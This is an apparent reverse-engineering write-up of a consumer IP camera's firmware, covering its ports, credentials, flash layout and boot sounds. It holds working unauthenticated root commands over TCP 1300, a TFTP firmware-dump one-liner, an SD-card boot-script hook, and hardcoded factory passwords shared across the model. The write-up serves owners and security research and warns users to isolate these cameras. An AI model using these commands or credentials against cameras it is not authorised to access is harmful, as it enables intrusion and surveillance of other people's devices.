# Firmware notes (YGT AJL33PQ0866 / Fullhan FH8626V100)

Reverse-engineering notes for the camera itself (the Linux system inside it), separate from
the [network protocol](../decode/PROTOCOL.md) the Home Assistant integration speaks.

Everything here was found on my own camera: model `AJL33PQ0866`, firmware
`YGT.AJL33PQ0866-v230511.1400`, built 2022‑08‑04.

> ⚠️ **Security warning.** This camera ships an **unauthenticated root command channel on
> TCP 1300** (see below). Anyone on the same network can run commands on it as root, with no
> password. Keep these cameras on an isolated VLAN with no internet access. This is the public
> vulnerability **CVE‑2026‑51402**.

## Hardware / OS

| | |
|---|---|
| SoC | Fullhan **FH8626V100** (ARMv6/v7, single core) |
| Kernel | Linux **4.9.129**, built `zt@fullhan` 2022‑08‑04 |
| libc | uClibc (gcc 6.5.0) |
| RootFS | SquashFS (xz), read‑only, on `/app` |
| Writable | JFFS2 on `/app/userdata` (config) and `/app/res` (resources) |
| Userland | BusyBox v1.26.2 (ash) |
| Sensors | GC1054 / JXF37 MIPI (per model) |
| Main app | `/app/abin/apollo` (RTSP server, device logic, boot sound) |

## Flash layout (`/proc/mtd`)

```
mtd0  0x010000  bootstrap
mtd1  0x010000  uboot-env
mtd2  0x030000  uboot
mtd3  0x300000  kernel        (uImage, Linux 4.9.129)
mtd4  0x080000  data          (JFFS2, rw)  -> /app/userdata
mtd5  0x080000  res           (JFFS2, rw)  -> /app/res
mtd6  0x3b0000  app           (SquashFS, ro) -> /app
```

Kernel command line: `console=ttyS0,115200 mem=39M mtdparts=spi_flash:...`. So there is also a
**serial/UART console** on `ttyS0` @ 115200 for anyone who prefers the hardware route.

## Open TCP ports (observed on my unit, on the LAN)

| Port | Service | Notes |
|------|---------|-------|
| 23 | BusyBox telnetd | root login; password unknown, common defaults fail (CVE‑2026‑51405) |
| 1300 | vendor `<SYSTEM>` channel | **unauthenticated command execution** (CVE‑2026‑51402) |
| 843 | vendor | also answered `<SYSTEM>`‑style probes; not characterised |
| 6688 | ONVIF + HTTP | ONVIF SOAP (`/onvif/*`) **and** JPEG snapshot (`/snapshot/PROFILE_000`); same admin login (CVE‑2026‑51404) |
| 8554 | RTSP | `rtsp://admin:admin123456@IP:8554/profile0` (main 1080p) / `profile1` / `profile2` |
| 16668 | vendor control | the local protocol the integration uses (needs the owner token) |

In the vendor's AP‑setup mode only 8554 is reported open; the command ports above are reachable
once the camera is on your normal Wi‑Fi. Getting it onto Wi‑Fi **without the vendor app** (e.g. the
app is dead) is possible via a QR code the camera films or an SD‑card config file — see
[`PROVISIONING.md`](PROVISIONING.md).

## Credentials (and how to extract them)

Three sets of credentials matter:

- **OwnerToken** — the 32‑char token the Home Assistant integration (and the vendor app) use to
  log in on port 16668. It is stored on the camera in
  `/app/userdata/ZJCONF/config/groupcfg.db` under the key `OwnerToken`.
- **RTSP / ONVIF users** — stored (obfuscated) in `/app/userdata/ipc.db`. They are NOT computed
  in the firmware; they are plain DB rows, so they are the same on every unit of a model unless
  changed. On this model (AJL33PQ0866):
  - `admin` / `admin123456` — normal user
  - `super` / `anjiasuper` — **factory super‑user** (full access; same on all units of the model —
    a security weakness, not something you set). Both work on RTSP and ONVIF. *(Live‑tested.)*

The obfuscation in `ipc.db` is `base64( bitwise‑NOT("key=value") )`, one record per line, after a
16‑byte header, with a 1‑byte length prefix on each decoded record.

### `tools/extract_credentials.py`

[`../tools/extract_credentials.py`](../tools/extract_credentials.py) pulls all of the above off a
camera **you own**, over the LAN, with no app and no prior token. It uses the port‑1300 backdoor
to set a temporary root password (cleared on reboot), reads the token, and pulls `ipc.db` over
TFTP to decode the users:

```sh
python3 tools/extract_credentials.py <camera-ip>
```

This is handy for first‑time setup of the integration: it is the easiest way to get the owner
token without the phone app.

## ONVIF — a standard protocol, enabled by default

The camera speaks **ONVIF on port 6688 out of the box** (no setting to turn on), authenticated
with the same `admin` / `admin123456`. Live probe of this unit returned:

- Device, **Media**, **Events**, **PTZ** and **Imaging** services all present.
- 3 media profiles → `rtsp://IP:8554/profile0` (1080p H264), `profile1` and `profile2` (640p).
- Snapshot: `http://IP:6688/snapshot/PROFILE_000`.
- **Events**: a PullPoint subscription delivers **local motion events** with no
  cloud (rule `YGMotionDetectorRule`, `IsMotion` `true`/`false`) — verified live
  (moving the camera on PTZ flips it within ~1 s). This is what Home Assistant's
  built‑in ONVIF integration turns into a motion `binary_sensor`. The vendor's
  own app instead gets motion alarms via the cloud push server, which is why the
  cloud‑free *custom* integration has no motion entity of its own.

So the camera can be used by any ONVIF client (Home Assistant's ONVIF integration, Frigate, a
standalone NVR, …) — including **PTZ over standard ONVIF** — without this custom integration.
The custom integration still adds the vendor‑only extras (the wide↔tele lens switch, which ONVIF
can't do, plus presets, OSD, motion toggle, speaker, sounds, clock sync).

## The port‑1300 command channel (how to get in, no password)

The service on TCP 1300 runs the body of a `<SYSTEM>…</SYSTEM>` message in a shell as **root**
and replies `<SYSTEM_ACK>ok</SYSTEM_ACK>`. It does not return the command's output (blind).

```sh
printf '<SYSTEM>id</SYSTEM>' | nc <IP> 1300      # -> <SYSTEM_ACK>ok</SYSTEM_ACK>
```

Because it is blind, there are two easy ways to actually use it:

**A. Get an interactive shell.** Set a temporary root password, then telnet in (port 23 is
already open). The password lives in RAM only, so a **reboot reverts it**:

```sh
printf '<SYSTEM>echo "root:TEMPPASS" | chpasswd</SYSTEM>' | nc <IP> 1300
telnet <IP>        # login: root / TEMPPASS
```

**B. Push files out with the camera's own `wget`/`tftp`** (the box has no `nc` outbound, but
`wget` and a `tftp` client work). This is how I dumped the firmware without writing anything:

```sh
# on a laptop: run a TFTP server (see original/README.md). Then, via port 1300:
printf '<SYSTEM>cd /tmp; tftp -p -b 1400 -l /dev/mtdblock6 -r app.bin <LAPTOP> 6969 &</SYSTEM>' | nc <IP> 1300
```

## Root via SD card (no network) — *untested*

`app_init.sh` runs this at every boot, as **root**, before the app starts:

```sh
# sd upgrade
if [ -d /mnt/sd/upgrade ] ; then
    if [ -f /mnt/sd/upgrade/iu.sh ] ; then
        cp /mnt/sd/upgrade/iu.sh /home/
    fi
    if [ -f /home/iu.sh ] ; then
        chmod +x /home/iu.sh
        /home/iu.sh -s          # <-- your script, as root
    fi
    rm -f /home/iu.sh
fi
```

So a file at **`/mnt/sd/upgrade/iu.sh`** on a FAT microSD runs **as root at boot**, with no
network and no password. This is the offline alternative to the port‑1300 channel, which
needs the camera already on a LAN — in the vendor's AP‑setup mode only 8554 is open, so port
1300 isn't reachable there. The SD hook works even on a camera that was never set up (dead app).

Example `iu.sh` — set a known root password and copy the credential DBs onto the card:

```sh
#!/bin/sh
echo "root:TEMPPASS" | chpasswd
cp /app/userdata/ipc.db /mnt/sd/                          # RTSP / ONVIF users
cp /app/userdata/ZJCONF/config/groupcfg.db /mnt/sd/       # owner token
```

Power on, remove the card, and decode the `.db` files on a PC (same obfuscation as the
"Credentials" section above). The script re‑runs every boot while the card is in, so remove
it when done.

**Untested on this unit** — read from `app_init.sh` in the firmware dump, not yet run on
hardware. Prior art: the `pingumacpenguin/FH86XX_Cameras` project documents the same `iu.sh`
SD hook on related FH86xx cameras.

## The boot voice ("welcome to use. OK")

The power‑on announcement is **two** clips, not one:

- `/app/res/wav/welcome.wav` — "welcome to use"
- `/app/res/wav/op0.wav` — the "OK" right after it

Both are played at startup by the **`noodles`** binary (not `apollo`; `noodles` stores the names
without the `.wav` extension, so grepping the binaries for `*.wav` finds nothing). No app setting
and no speaker‑volume change can silence them — volume 0 still plays them at full level (tested).
The other prompts in the same folder (`beep`, `doorbell`, `reset`, `upgrade`, `wifi_on`,
`wifi_unknown`, `prompt`) are for other events.

All prompts are **8 kHz, 16‑bit, mono PCM** WAV.

### Silencing them (reversible, no risk of a missing‑file glitch)

`/app/res` is a **writable JFFS2** partition, so the change persists across reboots. Rather than
delete the files (and hope the player tolerates a missing file), replace each with a short, valid
**silent** WAV of the same format. Make a 100 ms silent clip once:

```python
import struct
sr, n = 8000, 800                      # 8 kHz, 0.1 s
data = b"\x00\x00" * n                 # 16‑bit mono silence
hdr  = b"RIFF" + struct.pack("<I", 36 + len(data)) + b"WAVE"
hdr += b"fmt " + struct.pack("<IHHIIHH", 16, 1, 1, sr, sr*2, 2, 16)
hdr += b"data" + struct.pack("<I", len(data))
open("silent.wav", "wb").write(hdr + data)   # 1644 bytes
```

Then, from a root shell on the camera (back up first):

```sh
cp /app/res/wav/welcome.wav /app/userdata/welcome.wav.orig   # persistent backup
cp /app/res/wav/op0.wav     /app/userdata/op0.wav.orig
# copy silent.wav onto the camera (the box has wget; serve it over HTTP), then:
cp /tmp/silent.wav /app/res/wav/welcome.wav
cp /tmp/silent.wav /app/res/wav/op0.wav
sync
```

Reboot: the camera starts silent. To undo, copy the `.orig` files back.

The untouched originals are also inside the published `original/mtd5_res.bin` dump (it was read
before this change); extract them with `jefferson`/a JFFS2 mount if you lose the backups.

A factory reset or a firmware update may restore the originals.

## RTSP password

`admin` / `admin123456` on port 8554 for this model. It is **not** stored as plain text in the
flash — it is computed/checked inside the `apollo` binary, and differs per model. So there is no
config file to read it from; recovering it on a model where `admin123456` fails means reversing
`apollo` or using the PSIA endpoint below.

## Related public research / CVEs (2026)

Same SoC/firmware family (tested by others on model AJL30PG0803, fw v201222.1007):

- **CVE‑2026‑51402** – unauthenticated OS command injection via the `<SYSTEM>` protocol on
  TCP 1300 (what I used above).
- **CVE‑2026‑51403 / 51406** – unauthenticated PSIA API (`/PSIA/*`); `GET
  /PSIA/Security/AAA/users` reportedly returns admin credentials in plain text.
- **CVE‑2026‑51404** – unauthenticated JPEG snapshot on TCP 6688.
- **CVE‑2026‑51405** – BusyBox telnetd enabled by default.
- **CVE‑2026‑51407** – Wi‑Fi SSID/PSK stored in plain text in `/app/userdata/ifcfg.wlan0`.

Prior art for this chip family: the `pingumacpenguin/FH86XX_Cameras` project documents the same
port‑1300 `<SYSTEM>` channel and an SD‑card `iu.sh` hook on FH8616 units.

## The dumps

The seven raw partitions are in [`original/`](original/), published after redacting my own
data: the Wi‑Fi SSID/PSK (`mtd4`) and the per‑device UID `CTEI` (`mtd1`, `mtd3`) are blanked.
The vendor binaries and the camera's self‑signed TLS key (`mtd6`) are left in. See
[`original/README.md`](original/README.md) for the file list, checksums, redactions and how to
extract them.
